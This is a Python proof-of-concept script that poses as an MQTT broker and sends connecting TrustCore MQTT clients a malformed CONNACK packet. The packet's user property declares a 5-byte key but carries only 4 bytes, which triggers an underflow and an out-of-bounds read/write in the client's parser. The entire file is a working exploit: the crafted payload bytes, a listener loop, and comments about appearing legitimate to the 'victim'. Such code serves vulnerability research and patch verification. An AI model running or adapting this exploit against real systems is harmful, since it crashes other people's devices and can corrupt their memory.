#!/usr/bin/env python3
"""Send a CONNACK that trips the MQTT_parseUserProperty() underflow.

Run this script and point the TrustCore MQTT client at the listening port.
As soon as the client connects the script responds with a malformed CONNACK
whose single user property advertises a 5-byte key but only ships 4 bytes of
data. The parser in mqtt_msg.c trusts the length field, underflows propLen and
starts reading/writing past the end of the receive buffer, which typically
crashes the client process.
"""
from __future__ import annotations

import argparse
import socket
import sys
from typing import Tuple

# Control Packet Type = 0x20 (CONNACK)
# Remaining Length    = 0x0A (10 bytes follow)
#   0x00 : Connect Acknowledge Flags
#   0x00 : Reason Code (Success)
#   0x07 : Property length (7 bytes)
#       0x26         : User Property identifier
#       0x00 0x05    : UTF-8 key length = 5 (but only 4 bytes supplied)
#       0x41 0x41 0x41 0x41 : key data ("AAAA"), value string is missing entirely
MALICIOUS_CONNACK = bytes(
    [
        0x20,
        0x0A,
        0x00,
        0x00,
        0x07,
        0x26,
        0x00,
        0x05,
        0x41,
        0x41,
        0x41,
        0x41,
    ]
)


def accept_and_exploit(server: socket.socket) -> None:
    client, address = server.accept()
    with client:
        peer = f"{address[0]}:{address[1]}"
        # Read whatever CONNECT payload the victim sends so we look legit.
        try:
            client.settimeout(2.0)
            client.recv(4096)
        except socket.timeout:
            pass
        print(f"[*] Sending malformed CONNACK to {peer}")
        client.sendall(MALICIOUS_CONNACK)
        # Keeping the socket open gives the parser time to walk past the buffer.
        client.settimeout(5.0)
        try:
            client.recv(1)
        except socket.timeout:
            pass


def main() -> None:
    parser = argparse.ArgumentParser(description="Crash TrustCore MQTT client with malformed CONNACK user property")
    parser.add_argument("--host", default="0.0.0.0", help="address to bind (default: %(default)s)")
    parser.add_argument("--port", type=int, default=1883, help="TCP port to bind (default: %(default)s)")
    args = parser.parse_args()

    with socket.socket(socket.AF_INET6 if ":" in args.host else socket.AF_INET, socket.SOCK_STREAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((args.host, args.port))
        server.listen(1)
        print(f"[+] Listening on {args.host}:{args.port}")
        try:
            while True:
                accept_and_exploit(server)
        except KeyboardInterrupt:
            print("\n[!] Stopping server", file=sys.stderr)


if __name__ == "__main__":
    main()
